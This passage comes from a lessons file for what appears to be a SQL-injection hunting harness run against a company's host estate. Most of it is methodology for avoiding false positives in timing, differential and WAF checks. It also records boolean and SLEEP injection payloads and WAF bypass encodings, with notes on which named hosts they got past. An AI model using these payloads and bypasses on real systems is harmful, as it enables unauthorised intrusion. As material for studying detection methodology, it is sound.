  * **THE CONTROL MUST BE TIMED TOO** -- against ITS OWN host's baseline, never a global average.
  * **THE THRESHOLD IS THE SLEEP** -- a 4 s sleep means a candidate is a payload at least 3.0 s
    slower than the control.
  * **AND EVERY CANDIDATE IS RE-MEASURED** -- three payload repeats and three control repeats --
    **and it survives only if the SLOWEST CONTROL IS STILL FASTER THAN THE FASTEST PAYLOAD.**
    **A DELAY THAT HAPPENS ONCE IS NOT A DELAY.**
  * **A WAF THAT BLOCKS THE SLEEP IS A BLIND SPOT OF ITS OWN** -- a time-based injection behind a
    WAF that blocks `SLEEP` is invisible to the timing channel too, so the WAF hosts must be
    re-tried with the OBFUSCATED FORMS.
  * **THE TIMER MUST NOT INCLUDE THE DNS** -- resolve once before the clock starts, or a cold
    lookup on a slow resolver is itself a multi-second "delay" that reads as a finding.

**AND THE CLOSURE LINE THAT MAKES THE COVERAGE AUDITABLE:  "The differential channel, the
error-signature channel, the WAF channel and the timing channel were each exercised, with N
requests each, over M hosts."  A reviewer can then see exactly which channel is missing -- and if
one is, the closure is not a closure.**


---

## Lessons appended 2026-11-29 (seventh block) — the timing channel's noise floor is the CONTROL'S OWN SPREAD

### L-NOISEFLOOR — a single control is not a baseline; a host's own spread IS the baseline

**THE TIMING CHANNEL PRODUCED EXACTLY ONE CANDIDATE IN THE ESTATE, AND IT WAS A FALSE POSITIVE
THAT THE RE-MEASUREMENT KILLED.  THE REASON IS WORTH MORE THAN THE FINDING.**

**THE CANDIDATE: `rec.telekom.com?search=` -- the control `200` in 2.42 s, the MySQL sleep
payload `200` in 5.56 s, a delta of +3.14 s, which clears the 3.0 s threshold.**

**THE RE-MEASUREMENT: three payload repeats and three control repeats.  THE CONTROL TIMES WERE
8.453 s, 4.812 s AND 1.172 s -- THREE IDENTICAL REQUESTS, SPREADING BY SEVEN SECONDS.  THE MARGIN
(min payload − max control) WAS −7.19 s.**

**THE HAND MEASUREMENT, SIX IDENTICAL REQUESTS EACH:**

| | the range | the spread |
|---|---|---|
| **six IDENTICAL CONTROLS** | 2.890 s .. 6.750 s | **3.860 s** |
| **six IDENTICAL SLEEP PAYLOADS** | 1.563 s .. 9.156 s | **7.593 s** |

**min(payload) − max(control) = −5.19 s.  AND THE MEDIAN PAYLOAD (4.00 s) IS FASTER THAN THE
MEDIAN CONTROL (5.52 s).**

**SO THE RULE IS:  THE TIMING CHANNEL'S THRESHOLD MUST CLEAR THE HOST'S OWN NOISE FLOOR, AND THE
HOST'S NOISE FLOOR IS MEASURED BY THE SPREAD OF THE CONTROL -- NOT BY A SINGLE CONTROL.**

**THE SINGLE-CONTROL COMPARISON WAS WORTHLESS BECAUSE THE HOST IS SIMPLY SLOW AND VARIABLE, AND A
4-SECOND SLEEP SITS INSIDE A 3.9-SECOND CONTROL SPREAD.**

**THIS IS THE TIMING CHANNEL'S EXACT EQUIVALENT OF THE CONTROL-AGAINST-ITSELF TEST, AND IT MUST BE
BUILT THE SAME WAY:**
  * **THE DIFFERENTIAL CHANNEL'S CONTROL-AGAINST-ITSELF** compares two controls for a DIFFERENCE in
    CONTENT -- it kills the per-request identifiers (a UUID, a CSRF token, a correlation id).
  * **THE TIMING CHANNEL'S CONTROL-AGAINST-ITSELF** compares the SPREAD of several controls for a
    DIFFERENCE in TIME -- it kills the slow host, the cache miss, the backend's own variance and
    the network's variance.
  * **AND THE VERDICT MUST BE `min(payload) − max(control)`, NEVER `payload − control`.**  A single
    payload against a single control is a measurement of the two slowest things in the system.

**THE FIX IS ONE EXTRA LINE AND IT MAKES THE CHANNEL USABLE:**
  * **MEASURE THE CONTROL'S SPREAD FIRST** -- three identical controls -- **AND SET THE THRESHOLD
    ABOVE IT.**  A host whose control spreads by 3.9 s cannot be judged by a 3.0 s threshold at
    all; it needs a longer sleep, or it needs to be excluded from the timing channel with the
    reason recorded.
  * **OR USE A SLEEP LONG ENOUGH TO CLEAR THE NOISE** -- but that costs wall-clock on every
    request, so the noise floor has to be measured first to know how long is long enough.

**AND THE CANDIDATE'S REFLECTION WAS WORTH READING, BECAUSE IT SHOWS WHY THE PARAMETER MATTERS NOT
AT ALL:  THE MARKER APPEARED 48 TIMES, AND EVERY OCCURRENCE WAS THE PARAMETER ROUND-TRIPPED
THROUGH A LOCALE LINK'S `href` (`href="https://rec.telekom.com/?search=MARKERRC9&amp;locale=cs_CZ"`)
-- IT IS ECHOED BACK INTO THE PAGE'S OWN LINKS, NOT SENT TO A DATABASE.**

### L-WAFBLINDTIMING — the WAF blocks the SLEEP, and that is a blind spot of its own

**THE TIMING PASS'S VERDICT TABLE, OVER 2 172 REQUESTS: NO-SIGNAL 1 140, WAF 488, CANDIDATE 1.**
**SO 22 % OF THE SLEEP PAYLOADS NEVER REACHED THE APPLICATION AT ALL.**

**AND THE WAF'S RULE IS LEXICAL, NOT SEMANTIC:  THE UNICODE MODIFIER APOSTROPHE FORM, WHICH GETS
THE BOOLEAN PAIR THROUGH ON SEVEN HOSTS, IS BLOCKED ON EVERY ONE OF THEM WHEN THE PAYLOAD CARRIES
THE WORD `SLEEP` -- SO THE WAF MATCHES THE `SLEEP` KEYWORD EVEN WHEN THE QUOTE IS OBFUSCATED.  THE
DOUBLE URL-ENCODING GETS THE WHOLE PAYLOAD THROUGH ON SIX OF THE EIGHT BYPASS HOSTS -- AND THERE IS
STILL NO DELAY (32 TIMED REQUESTS, 0 CANDIDATES).**

**SO THE TIMING CHANNEL HAS TO BE RE-RUN THROUGH THE BYPASS, EXACTLY AS THE DIFFERENTIAL CHANNEL
WAS, AND THE ANSWER IS THE SAME:  THE CLASS STAYS CLOSED.**


---

## Lessons appended 2026-11-29 (eighth block) — a boolean pair whose two halves are the SAME STRING is not a boolean pair

### L-DEGENERATEPAIR — never DERIVE the second half of a boolean pair by string-replacing the first

**THE BOOLEAN PAIR'S TWO HALVES MUST BE TWO DIFFERENT STRINGS, AND THE HARNESS MUST PROVE IT.**

**THE DEFECT, FOUND BY ONE OF THIS HUNT'S OWN PARALLEL WORKERS:  THE `waf_bypass()` PATH BUILT THE
SECOND HALF WITH `.replace("'1'='1", "'1'='2")`.**  **AND THAT REPLACE IS A NO-OP FOR THREE OF THE
FOUR OBFUSCATION FORMS:**
  * **the unicode modifier apostrophe** carries `U+02BC` (`ʼ`), never an ASCII `'`;
  * **the double URL-encoding** carries `%27`, never an ASCII `'`;
  * **the backslash escape** carries `\'`, never a bare `'`.

**SO FOR THOSE THREE FORMS THE "BOOLEAN PAIR" WAS THE SAME STRING SENT TWICE.**

**AND A PAIR THAT IS THE SAME STRING SENT TWICE PRODUCES TWO IDENTICAL REQUESTS -- AND THE HOST'S
OWN PER-REQUEST NOISE (a correlation id, a CSRF token, a per-request cookie) THEN MAKES THEM
DIFFER, SO THE HARNESS REPORTS A DIFFERENTIAL WHERE THERE IS NONE.**  **THIS IS A FALSE POSITIVE
GENERATOR BUILT OUT OF A ONE-LINE DEFECT, AND IT LOOKED LIKE A FINDING.**

**THE FIX IS TWO THINGS, AND BOTH ARE GENERAL:**
  * **WRITE THE SECOND HALF OUT, EXPLICITLY, FOR EVERY FORM.**  **A tuple of forms carries its own
    B half: `('the unicode modifier apostrophe', A, B, headers)`.**  **A derived half is a half
    that silently degenerates the moment the spelling changes.**
  * **AND ASSERT THAT THE TWO HALVES DIFFER, IN THE HARNESS.**  **If `a == b`, the row is not a
    verdict at all -- it is `DEGENERATE-PAIR`, and it is counted separately so it can never be read
    as a candidate.**  **THIS IS THE SAME DISCIPLINE AS THE CONTROL-AGAINST-ITSELF TEST, APPLIED TO
    THE REQUEST INSTEAD OF THE RESPONSE.**

**THE RE-RUN AFTER THE FIX, ON THE EIGHT BYPASS HOSTS x 4 FORMS x 8 PARAMETERS = 256 ROWS:
NO-SIGNAL 148, STILL-BLOCKED 108, DIFFERENTIAL 0.**

**AND THE GENERAL RULE FOR ANY OBFUSCATION LIST:  THE LIST AND ITS PAIR MUST BE WRITTEN AS ONE
STRUCTURE, NEVER AS A BASE STRING AND A RULE FOR MUTATING IT.**  **A base plus a mutation rule is
two things that have to agree, and they will stop agreeing the first time somebody adds a form
whose spelling does not contain the rule's literal.**

### L-DERIVEDPAIR — the same class of defect, and the general test

**THE GENERAL TEST FOR "IS THIS ACTUALLY A PAIR?":  PRINT THE TWO HALVES AND LOOK AT THEM.**  **A
pair whose halves differ in EXACTLY ONE CHARACTER is a well-formed boolean pair** -- and that is the
same one-character property the echo test relies on, so **the same check serves both.**  **A pair
that differs in zero characters is not a pair; a pair that differs in the WRONG character (the
parameter name, an encoding) is not a pair either.**

**SO:  THE ASSERTION BELOW COSTS ONE LINE AND IT IS WORTH IT, BECAUSE THE FAILURE MODE IS A
FINDING THAT LOOKS REAL.**
```python
if a == b:
    row['verdict'] = 'DEGENERATE-PAIR'   # NOT a candidate, NOT a negative -- a defect in the test
    continue
```


---

## Lessons appended 2026-11-29 (ninth block) — a WAF verdict that can fire on the CONTROL is not a verdict

### L-WAFHEADER — the edge header is a LABEL; the verdict is a differential against the control

**THE RULE THIS HUNT ALREADY HAD, IN ONE SENTENCE:  "A 'WAF blocked it' VERDICT IS A
DIFFERENTIAL: THE CONTROL MUST BE THE APPLICATION AND THE PAYLOAD MUST BE BLOCKED."**

**AND THEN THE HARNESS IMPLEMENTED IT WRONG, IN THE MOST NATURAL WAY POSSIBLE.**

**THE HARNESS HAD A PER-RESPONSE HELPER, `is_waf(status, body, headers)`, AND IT CONTAINED THIS
LINE:**
```python
if 'cloudwaf' in (hdrs.get('server', '') or '').lower():
    return True
```

**AND THAT LINE IS EXACTLY BACKWARDS, AND MEASURED LIVE:**
  * **CLOUDFRONTING FRONTS *EVERY* RESPONSE OF A FRONTED HOST -- INCLUDING THE SUCCESSFUL `200`
    APPLICATION DOCUMENTS.**  Measured on `blog.test.tsi-if.otc-service.com`: **the control answers
    `200` with 15 154 bytes of the application's own page and `Server: CloudWAF`; the payload
    answers `418`.**  **SO THE HEADER CHECK CLASSIFIED THE CONTROL AS A WAF -- WHICH MEANS THE
    BOOLEAN PAIR WAS NEVER COMPARED, AND THE HOST WAS SILENTLY EXCLUDED FROM THE SWEEP.**
  * **AND THE REAL BLOCK PAGES DO NOT CARRY THE HEADER AT ALL.**  **THE CLOUDFRONTED BLOCK PAGE
    ARRIVES WITH `Server: elb` AND PUTS `CloudWAF` IN THE PAGE'S OWN
    `<meta name="Server" content="CloudWAF">` -- so the header check fired on the APPLICATION
    RESPONSE AND NOT ON THE BLOCK PAGE.**

**THE CONSEQUENCE IS THE MOST PAINFUL SHAPE A HARNESS DEFECT CAN HAVE:  IT EXCLUDED PRECISELY THE
HOSTS THAT MATTER MOST.**  **THE CLOUDFRONTED HOSTS ARE EXACTLY THE ONES WHERE A WAF BLOCKS THE
PLAIN PAYLOAD AND AN OBFUSCATED FORM GETS THROUGH -- SO THE BROKEN CHECK SYSTEMATICALLY REMOVED
THE HOSTS WHERE A WAF-BYPASS BLIND SPOT COULD BE FOUND, AND REPORTED A SMALLER LIST OF BYPASS
HOSTS THAN REALLY EXIST.**

**THE FIX, AND IT IS GENERAL:**
```python
def is_waf(status, body, headers=None):
    b = body or ''
    # **A SUCCESSFUL RESPONSE IS THE APPLICATION -- WHATEVER THE EDGE SAYS.**
    if status in (200, 201, 202, 204, 301, 302, 304, 307, 308) and not WAFSIG.search(b):
        return False
    if WAFSIG.search(b):
        return True
    if status in (403, 406, 418, 444, 451, 493, 520, 521, 522, 523, 524):
        return True
    return False
```
**THE SERVER HEADER IS NOW A LABEL TO REPORT, NOT A VERDICT TO RETURN.**

### L-VERDICTNEEDS2 — a verdict that inherently needs TWO responses cannot live in a one-response helper

**THE GENERAL RULE THIS DEFECT TEACHES, AND IT IS THE MOST PORTABLE LESSON IN THIS FILE:**

**A VERDICT THAT CAN FIRE ON THE CONTROL IS NOT A VERDICT -- IT IS A LABEL.**  **AND A VERDICT
THAT INHERENTLY REQUIRES TWO RESPONSES (THE CONTROL AND THE PAYLOAD) CANNOT BE COMPUTED BY A
HELPER THAT IS GIVEN ONE RESPONSE.**

**SO SPLIT THE HELPER IN TWO:**
  * **THE PER-RESPONSE HELPER MAY ONLY CLASSIFY THE RESPONSE** -- "this document is a block page",
    "this document is the application", "this status is a redirect".  **It must never return a
    verdict about the PAIR.**
  * **THE PAIR VERDICT IS COMPUTED WHERE BOTH RESPONSES ARE IN HAND** -- `if is_block(payload) and
    not is_block(control): verdict = 'WAF'`.

**AND THE ASSERTION THAT CATCHES IT:  RUN THE HELPER ON THE CONTROL.**  **IF `is_waf(control)` IS
TRUE FOR A HOST WHOSE CONTROL IS THE APPLICATION'S OWN DOCUMENT, THE HELPER IS WRONG.**  **THIS IS
THE PER-REQUEST EQUIVALENT OF THE OBSERVER CONTROL, AND IT COSTS ONE LINE.**

**AND THE SAME RULE APPLIES TO EVERY OTHER PER-RESPONSE VERDICT IN A SWEEP:**  **AN ERROR-SIGNATURE
CHECK MUST LOOK AT THE PAYLOAD, NOT AT THE CONTROL; A "THE PARAMETER IS IGNORED" CHECK MUST COMPARE
TWO DIFFERENT VALUES OF THE PARAMETER; AND NONE OF THEM MAY BE TRUE OF A SUCCESSFUL APPLICATION
RESPONSE.**

**THE OBVERSE IS ALSO WORTH WRITING DOWN, BECAUSE IT IS THE TEMPTATION:  IT IS VERY TEMPTING TO
TREAT "THE EDGE'S HEADER SAYS CLOUDFRONTED" AS "THE EDGE BLOCKED THIS".  **THE HEADER SAYS WHERE
THE RESPONSE CAME FROM; IT SAYS NOTHING ABOUT WHETHER THE REQUEST WAS ALLOWED.**  **THE STATUS AND
THE DOCUMENT SAY WHETHER THE REQUEST WAS ALLOWED.**


---

## Lessons appended 2026-11-29 (tenth block) — the THREE-WAY REGION TEST, which replaces the list

### L-THREEREGION — classify every DIFFERING REGION, do not compare the whole body

**THE ECHO NORMALISER IS A LIST OF KNOWN ENCODINGS, AND THE LIST IS NEVER FINISHED.**  **THE
WORDPRESS PASS PROVED IT ON A REAL ESTATE:  38 "DIFFERENTIALs" OVER 13 HOSTS, EVERY ONE OF THEM
THE PAYLOAD ECHOED BACK IN AN ENCODING THE LIST DID NOT COVER** -- a Nuxt 404 `<title>`, an ASP.NET
`access_denied.aspx` `sURL` inside an `href`, a Next.js flight payload's `urlParts`, a
`<meta http-equiv="refresh">` URL.  **ALL THIRTEEN WERE CORRECTLY ESCAPED AND NONE WAS A FINDING.**

**AND THE CONTROL-AGAINST-ITSELF TEST CANNOT CATCH THAT CLASS**, BECAUSE **THE CONTROL DOES NOT
CARRY THE PAYLOAD -- SO THE CONTROL'S STABILITY SAYS NOTHING ABOUT WHETHER THE DIFFERENCE IS THE
ECHO.**

**THE COMPLETE TEST CLASSIFIES EVERY DIFFERING REGION, AND IT IS THREE PARTS:**

  1. **THE ECHO REGION -- the region's differing characters are a SUBSET of the two payloads'
     differing characters.**  **A BOOLEAN PAIR DIFFERS IN EXACTLY ONE CHARACTER, SO THIS SET IS
     TINY AND KNOWN, AND THE TEST IS INDEPENDENT OF HOW THE ECHO IS ENCODED.**
  2. **THE NOISE REGION -- the region's differing characters are also in the diff between TWO
     IDENTICAL CONTROLS.**  **THAT IS THE HOST'S OWN PER-REQUEST VALUE (A CACHE-BUSTER, A NONCE, A
     CORRELATION ID), AND IT IS NOT EVIDENCE OF ANYTHING.**
  3. **THE UNKNOWN REGION -- neither.**  **THAT IS THE ONLY KIND OF REGION THAT IS A CANDIDATE.**

**AND THE VERDICT IS:  IF EVERY REGION IS AN ECHO REGION OR A NOISE REGION, IT IS AN ECHO.  IF ANY
REGION IS UNKNOWN, IT IS A DIFFERENTIAL AND IT IS LOOKED AT BY HAND.**

**WHY THIS IS BETTER THAN EVERYTHING ELSE:  IT IS A MEASUREMENT OF WHAT ACTUALLY DIFFERS, NOT A
GUESS ABOUT HOW THE ECHO IS ENCODED.**  **THE LIST-BASED NORMALISER IS A GUESS; THIS IS A
MEASUREMENT.  **AND THE NOISE REGION IS FOUND AUTOMATICALLY -- NO LIST OF PER-REQUEST IDENTIFIERS
NEEDS TO BE MAINTAINED, BECAUSE THE CONTROL MEASURES THE NOISE DIRECTLY.**

### L-SCOPE-LIST — AUDIT THE HOST LIST AGAINST A FRESH RESOLUTION BEFORE CLAIMING ESTATE-WIDE COVERAGE

**THE ESTATE SWEEP RAN OVER `full_live.txt` (27 826 NAMES, 6 826 IN SCOPE).  THE AUDIT RESOLVED
THE FRESH HARVEST'S 61 656 NAMES (18 902 LIVE) AND COMPARED EVERY ONE WITH THE CORPUS:  203 LIVE
HOSTS WERE MISSING, 38 OUT OF SCOPE, AND 165 IN SCOPE AND NEVER SWEPT.**

**SO THE ESTATE-WIDE CLAIM WAS 6 826 OF ~6 991 -- A 2.4 % HOLE THAT NOBODY MEASURED.**  **A CORPUS
FILE IS A SNAPSHOT OF ONE SESSION'S ENUMERATION, AND THE ENUMERATION IS NEVER FINISHED.**

**THE AUDIT IS CHEAP (ONE DoH RESOLUTION PER NAME, PARALLEL) AND IT IS THE DIFFERENCE BETWEEN "THE
CLASS IS CLOSED ESTATE-WIDE" AND "THE CLASS IS CLOSED ON THE LIST I HAPPENED TO HAVE."**

### L-QUOTEINERT — read the quoting before you call a served value injectable

**SEE `hunt-sqli`'s `L-QUOTEINERT` AND `triage-validation`'s `L-QUOTEINERT`.**

**THE ONE-LINE VERSION:  **A VALUE SERVED IN **DOUBLE QUOTES** IS INERT;  **IN BACKTICKS IT IS
LIVE.**  **AND A `${...}` FOUND IN STORED DATA IS A POINTER TO THE PRODUCER, NOT A FINDING BY
ITSELF.**

**THE MEASURED CASE:  `VITE_APP_ORG_NAME: "${orgName}",` IN A PER-TENANT `config.js` SERVED AS
`application/javascript`, LOADED BY `<script src>`, WITH **NO CSP**.  **THE INJECTION PATH WAS
OPEN AND THE VALUE AS SERVED WAS INERT -- SO THE LEAD WAS A **SERVER-SIDE GENERATION BUG** AND
NOT A CLIENT-SIDE INJECTION.**

### L-GRAPHQLFILTER — the GraphQL carrier is a channel a URL sweep silently skips

**SEE `hunt-sqli`'s `L-GRAPHQLFILTER`.**

**THE ONE-LINE VERSION:  **A GRAPHQL ARGUMENT TRAVELS INSIDE THE QUERY, SO A PARAMETER SWEEP
NEVER REACHES IT -- AND THE `*WhereInput` OBJECTS IN THE INTROSPECTION ARE THE PARAMETER MAP,
WITH EVERY FILTER FIELD NAMED.**  **AND THE SERVER IS IDENTIFIED BY ITS **ERROR SHAPE**, NOT BY
THE WORD "GRAPHQL" IN A 404 PAGE.**

### L-ERRISERROR — an error signature must require an error shape

**SEE `hunt-sqli`'s `L-ERRISERROR` AND `triage-validation`'s `L-ERRISERROR`.**

**THE ONE-LINE VERSION:  **A REGEX THAT MATCHES "PostgreSQL" WILL FIRE ON A SCHEMA DOCUMENT
THAT DESCRIBES ITS OWN BACKING STORE.  **DEMAND THE COLON, THE PUNCTUATION, THE ERROR PHRASE.**

### L-MAPTAIL — the source map is the fastest route to the parameter map, and its `sourcesContent`
is at the tail

**SEE `hunt-sqli`'s `L-MAPTAIL`.**

**THE ONE-LINE VERSION:  **A VITE MAP'S KEY ORDER PUTS THE GIANT `mappings` STRING FIRST, SO
`sourcesContent` IS **NOT** IN THE FIRST 64 KB -- READ ONE MAP PER DISTINCT BUILD IN FULL.  **AND
THE MAP'S `src/common/services/api.ts` IS THE APPLICATION'S OWN OBJECT LITERAL OF EVERY ENDPOINT
IT CALLS, WHICH IS HOW A 39-ENDPOINT API MAP WAS DERIVED INSTEAD OF GUESSED.**

### L-ZEROSWEEP — a clean zero from a sweep must be checked against a known-good request

**SEE `triage-validation`'s `L-ZEROSWEEP`.**

**THE ONE-LINE VERSION:  **A CHUNK SWEEP PRINTED A PERFECT ZERO BECAUSE A PATH WAS SPLIT AS IF IT
WERE A URL.  **EVERY ZERO-PRINTING SWEEP MUST BE RUN ONCE ON A REQUEST KNOWN TO ANSWER.**

### L-PAIRMATRIX — a single crossed request is not the test for a binding between two values

**SEE `triage-validation`'s `L-PAIRMATRIX`.**

**THE ONE-LINE VERSION:  **MEASURE THE MATRIX OF (FIRST HALF, SECOND HALF), AND READ THE ERROR
TEXT -- "invalid redirect_uri" AND "invalid client" ARE DIFFERENT VERDICTS.**

### L-ROOTPATHVOID — a query parameter at the root of an SPA is read by nothing

**SEE `hunt-sqli`'s `L-ROOTPATHVOID` AND `triage-validation`'s `L-SCOPEOFZERO`.**

**THE ONE-LINE VERSION:  **AN SPA SERVES THE SAME SHELL FOR EVERY PATH AND EVERY QUERY STRING, SO
`GET /?name=<PAYLOAD>` READS NOTHING -- **FIND THE PATH THE PARAMETER ACTUALLY TRAVELS (THE BUNDLE
NAMES IT) BEFORE SWEEPING**, AND NEVER REPORT A ROOT-PATH ZERO AS A CLOSURE.**

### L-MINERQUALITY — validate a mined parameter name before you send it

**SEE `hunt-sqli`'s `L-MINERQUALITY` AND `triage-validation`'s `L-MINERQUALITY`.**

**THE ONE-LINE VERSION:  **A REGEX MATCHING JS OBJECT-LITERAL KEYS YIELDS VARIABLES (`e`, `a`,
`n`), NOT PARAMETERS -- SO VALIDATE THE MINED SET (LENGTH, NO ARRAY-INDEX NOTATION, A REAL CARRIER
TAG) AND PUBLISH HOW MANY SURVIVED, AND ASSERT THAT THE FILE THE SWEEP READS IS NOT EMPTY.**

### L-ADJUDICATORNOTWEAKER — the arbiter's noise list must be the union of every list the detectors use

**SEE `hunt-sqli`'s `L-ADJUDICATORNOTWEAKER` AND `triage-validation`'s `L-ADJUDICATORNOTWEAKER`.**

**THE ONE-LINE VERSION:  **THE ADJUDICATOR WAS THE WEAKEST LINK (5 NOISE PATTERNS AGAINST THE
DETECTOR'S 17), AND IT MANUFACTURED SURVIVORS OUT OF THE CLOUDWAF PER-REQUEST TOKEN -- SO PUT THE
LIST IN ONE MODULE, IMPORT IT EVERYWHERE, AND RE-ADJUDICATE EVERY CANDIDATE WHEN IT CHANGES.**

### L-UNREACHABLE — report the coverage in four buckets

**SEE `triage-validation`'s `L-UNREACHABLE`.**

**THE ONE-LINE VERSION:  **117 OF 147 "WAF" HOSTS WERE BLOCKED **AT THE CONTROL** -- UNREACHABLE,
NOT UNTESTED -- AND 6 101 OF 11 135 PAIRS WERE VOID BECAUSE THE CONTROL VARIES BY ITSELF, SO THE
COVERAGE MUST BE REPORTED AS ADJUDICATED / VOID / UNREACHABLE / WAF-BLOCKED.**

### L-UNSTABLESURFACE — a surface that is not byte-stable manufactures differentials out of nothing

**SEE `hunt-sqli`'s `L-UNSTABLESURFACE` AND `triage-validation`'s `L-SCOPEOFZERO`.**

**THE ONE-LINE VERSION:  **CANONICALISE BEFORE DIFFING (A JSON BODY WITH ITS KEYS SORTED), AND MAKE
THE SURFACE'S STABILITY A GATE (TWO IDENTICAL CONTROLS THAT DIFFER -> THE VERDICT IS `UNSTABLE`, A
VOID).  **AND THE CHEAPEST DECISIVE TEST:  **IF THE INJECTED PAYLOAD NEVER APPEARS IN THE OUTPUT,
THE DIFFERENCE IS THE HOST'S OWN NOISE.**

### L-VACUITYFIRST — two benign values first, and the result is a LABEL, never a skip

**SEE `hunt-sqli`'s `L-VACUITYFIRST` AND `L-VACUITYLABEL`.**

**⚠ CORRECTED IN PLACE (2026-11-30):  **THE ORIGINAL FORM OF THIS LESSON SAID THE PARAMETER
"REACHES NO FILTER" WHEN TWO BENIGN VALUES AGREE.  **THAT IS **WRONG** -- **AN EXACT-MATCH LOOKUP
MISSES ON BOTH ARBITRARY VALUES, AND A LOCAL KNOWN-VULNERABLE ENDPOINT PROVED IT:  THE
PARAMETER LOOKED INERT WHILE IT WAS INJECTABLE.  **SO:  **ALWAYS SEND THE INJECTION PAIR, AND NAME
THE LABEL "THIS VALUE MATCHES NOTHING".**

**THE ONE-LINE VERSION:  **SEND TWO DIFFERENT BENIGN VALUES AND COMPARE THEM CANONICALLY -- **AND
USE THE RESULT TO LABEL THE ROW, **NEVER** TO SKIP THE INJECTION PAIR.**

### L-STRIPORDER — sort the spellings longest-first

**SEE `hunt-sqli`'s `L-STRIPORDER`.**

**THE ONE-LINE VERSION:  **A SET OF THE PAYLOAD'S SPELLINGS HAS NO ORDER, AND A SHORT FORM APPLIED
FIRST DESTROYS A LONGER ONE'S MATCH -- **SO SORT LONGEST-FIRST, ALWAYS.**

### L-SELFTEST — run the harness on an input known to differ, before every sweep

**SEE `hunt-sqli`'s `L-SELFTEST`.**

**THE ONE-LINE VERSION:  **A HARNESS THAT PRINTS A ZERO MUST BE PROVEN ABLE TO SAY "DIFFERENTIAL"
WHEN A REAL VALUE DIFFERS -- **SIX CASES WITH KNOWN RIGHT ANSWERS, AND THE HARD ONE IS THE REAL
DIFFERENCE **ALONGSIDE** THE ECHOED PAYLOAD.**

### L-SHAPELADDER — a boolean sweep needs a LADDER of shapes, not one pair

**SEE `hunt-sqli`'s `L-SHAPELADDER`.**

**THE ONE-LINE VERSION:  **`X' AND '1'='1` AGAINST `X' AND '1'='2` **CANNOT DIFFER ON AN
EXACT-MATCH OR NUMERIC PARAMETER** -- BOTH HALVES MATCH NOTHING -- **SO THE LADDER CARRIES THREE
SHAPES (THE STRING-AND, THE NUMERIC-AND AND **THE STRING-OR, WHICH IS THE UNIVERSAL ONE**) AND
STOPS AT THE FIRST DIFFERENTIAL.**

### L-VACUITYLABEL — a measurement may label a row; it may not skip a test

**SEE `hunt-sqli`'s `L-VACUITYLABEL`.**

**THE ONE-LINE VERSION:  **TWO BENIGN VALUES GIVING THE SAME DOCUMENT DOES **NOT** PROVE A PARAMETER
IS INERT -- **AN EXACT-MATCH LOOKUP MISSES ON BOTH -- **SO ALWAYS SEND THE PAIR, AND NAME THE
LABEL "THIS VALUE MATCHES NOTHING".**

### L-GENERATORORDER - one assembler is the only entry point for a multi-generator document

**SEE `triage-validation`'s `L-GENERATORORDER`.**

**THE ONE-LINE VERSION:  **A GENERATOR THAT TRUNCATES FROM ITS OWN MARKER TO THE END MUST BE RUN IN ASCENDING ORDER, AND **ONE ASSEMBLER** RUNS THEM, ORDERS THE BLOCKS AND **VERIFIES** THE INVARIANT ITSELF -- **BECAUSE RUNNING ONE OUT OF ORDER SILENTLY DELETES THE SECTIONS THAT FOLLOW.**

### L-NOISESLOT — the per-request noise is identified BY ITS CONTEXT

**SEE `hunt-sqli`'s `L-NOISESLOT` AND `L-RESIDUALVOID`.**

**THE ONE-LINE VERSION:  **MASK THE PER-REQUEST NOISE **WHERE** IT IS (THE SAME PREFIX AND SUFFIX
SURROUND IT), **NOT** BY ITS VALUE (THE CANDIDATE'S IS RANDOM AND DIFFERENT) **AND NOT** BY A
PATTERN (THE SERVICENOW NONCE IS 8 HEX CHARACTERS).  **AND A RESIDUAL ON A SURFACE WHOSE CONTROLS
DIFFERED IS **A VOID, NOT A DIFFERENTIAL**.**

### L-VERDICTCONSISTENT — the summary verdict must agree with every part's verdict

**SEE `hunt-sqli`'s `L-VERDICTCONSISTENT`.**

**THE ONE-LINE VERSION:  **IF ANY SHAPE OF THE LADDER COULD NOT BE ADJUDICATED, THE ROW IS **NOT** A
NEGATIVE -- **AND THE ASSERTION IS TO PRINT THE VERDICT AND THE DETAIL TOGETHER.**

**AND THE **FIFTH** INSTANCE OF THIS,  **MEASURED ON **TWO** REAL ROWS OF THE PREFIX CORPUS**:  **THE REPLAY GATE DOWNGRADED A SHAPE FROM `DIFFERENTIAL` TO `NON-REPRODUCING`  --  **AND THE ROW'S VERDICT STILL SAID `DIFFERENTIAL`,  **WHILE ITS OWN DETAIL SAID "**THE FIRST PAIR DIFFERED BUT THE REPLAY DID NOT ... **NOT AN INJECTION**".**  **THE CAUSE WAS **ONE LINE**:  **THE `diff_detail` WAS ASSIGNED **INSIDE** THE `if v == 'DIFFERENTIAL':` BLOCK **BUT AFTER** THE REPLAY HAD ALREADY CHANGED `v`**  --  **SO `diff_detail` WAS SET EVEN WHEN THE SHAPE HAD BEEN DOWNGRADED.**

**AND THE FIX,  **WHICH IS THE GENERAL RULE:  **A DOWNGRADE MUST **CLEAR** THE RECORDED DIFFERENTIAL**  --  **SO THE ROW'S VERDICT CAN NEVER DISAGREE WITH ITS OWN SHAPE VERDICTS.**  **AND THE GATE ORDER MATTERS TOO:  **THE **SAME-PAYLOAD-TWICE** GATE RUNS **BEFORE** THE REPLAY**,  **BECAUSE IT IS **STRICTLY STRONGER** (IT PROVES **CAUSATION**,  THE REPLAY PROVES ONLY **REPRODUCIBILITY**)  **AND IT IS **ONE** REQUEST AGAINST THE REPLAY'S **TWO**.

### L-GENERATORORDER - make the generators order-independent, and splice the sections from files

**SEE `triage-validation`'s `L-GENERATORORDER`.**

**THE ONE-LINE VERSION:  **A GENERATOR REPLACES **ONLY** ITS OWN SECTION, EVERY GENERATOR ALSO WRITES ITS BLOCK TO **ITS OWN FILE**, AND THE ASSEMBLER **SPLICES** THOSE FILES INTO THE DOCUMENT **IN ORDER** -- **SO THE ORDER IS A PROPERTY OF THE ASSEMBLER AND NOT OF THE RUN ORDER.**

### L-AUTHVOID — a 401, or a 400 that does not change with the parameter, is a VOID, not a negative

**THE TRAP, AND IT IS THE FINAL FORM OF THE VOID-ZERO TRAP:  **AN INJECTION HARNESS THAT SENDS
ITS PAYLOAD TO AN ENDPOINT AND RECORDS "NO DIFFERENCE" HAS MEASURED **THE AUTH MIDDLEWARE**,
NOT THE PARAMETER.  **THE AUTH MIDDLEWARE ANSWERS 401 BEFORE ANY HANDLER RUNS, SO THE PAYLOAD
NEVER REACHED A QUERY, AND "THE PARAMETER IS NOT INJECTABLE" IS **NOT** WHAT WAS MEASURED.**

**THE TWO SHAPES OF THE VOID, AND THEY MUST BE SEPARATED BY MEASUREMENT:**
